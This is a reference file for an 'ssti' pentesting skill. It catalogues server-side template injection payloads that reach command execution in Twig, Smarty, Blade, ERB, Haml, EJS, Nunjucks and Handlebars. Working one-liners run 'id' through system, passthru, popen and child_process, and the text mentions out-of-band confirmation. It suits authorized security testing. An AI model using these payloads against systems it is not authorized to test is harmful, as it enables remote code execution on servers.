# ssti: key vulnerabilities

Reference material for the `ssti` skill, moved out of SKILL.md unchanged.

## Key Vulnerabilities (continued)
### Smarty / Twig / Blade (PHP)

Twig sandbox bypasses are version-specific. The canonical historical gadget (Twig 1.x) registered `system` as an undefined-filter callback, then invoked it through the filter pipeline:

```twig
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

In Twig 2.x / 3.x, `_self` returns the template name as a string and does not expose `.env`. Without the sandbox extension, the array filters accept a PHP callable name, which is the modern one-liner:

```twig
{{['id']|filter('system')}}
{{['id']|map('passthru')|join}}
{{['id','']|sort('passthru')|join}}
```

With the sandbox enabled these are blocked; bypasses then depend on the loaded extensions and policy — consult Twig's published security advisories for the installed version.

Smarty `{php}...{/php}` was the historical RCE primitive; since Smarty 3.1 it exists only in the `SmartyBC` class (gone in 5). On modern Smarty, the surface is static-method invocation and template-object reflection — `{$smarty.template_object->smarty->...}` walks back to the Smarty engine, and direct static calls on whitelisted classes (e.g. `{Smarty_Internal_Write_File::writeFile(...)}` on misconfigured installs) reach the filesystem. Probe with `{$smarty.version}` and a read; do not write files to prove it.

Blade (Laravel) compiles templates to PHP on first render and caches the compiled output, so the dangerous paths are runtime: `Blade::render($userControlledString, ...)`, `Blade::compileString(...)` with user input, or any reachable `@php ... @endphp` block whose body is composed from user input — all three are direct RCE.

### ERB / Haml (Ruby)

Direct Ruby evaluation — backticks are the shortest path that *reflects* command output:

```erb
<%= `id` %>
<%= IO.popen('id').read %>
<% require 'open3'; out, _ = Open3.capture2('id'); %><%= out %>
<%= system('id') %>
```

The first three render the command's stdout into the response. `system('id')` returns `true`/`false` and prints the command output to the *server's* stdout, not the HTTP body — useful for confirming execution succeeded but not for capturing output. Pair with OAST or a side-effect (file write, DNS lookup) when the response doesn't reflect anything.

Haml is the same risk surface in different syntax. `instance_eval` / `class_eval` chained off any reachable object becomes RCE.

### Handlebars / Nunjucks / EJS (JavaScript)

EJS evaluates inline JavaScript:

```ejs
<%= require('child_process').execSync('id').toString() %>
```

Nunjucks via constructor walk on reachable objects:

```nunjucks
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
```

Handlebars itself is harder (default helpers are restricted), but custom helpers that pass arguments to `eval`, `Function`, or `child_process` re-open the surface. Also probe for prototype pollution as an SSTI amplifier — once `Object.prototype` is polluted, downstream template logic may execute attacker-controlled code paths.
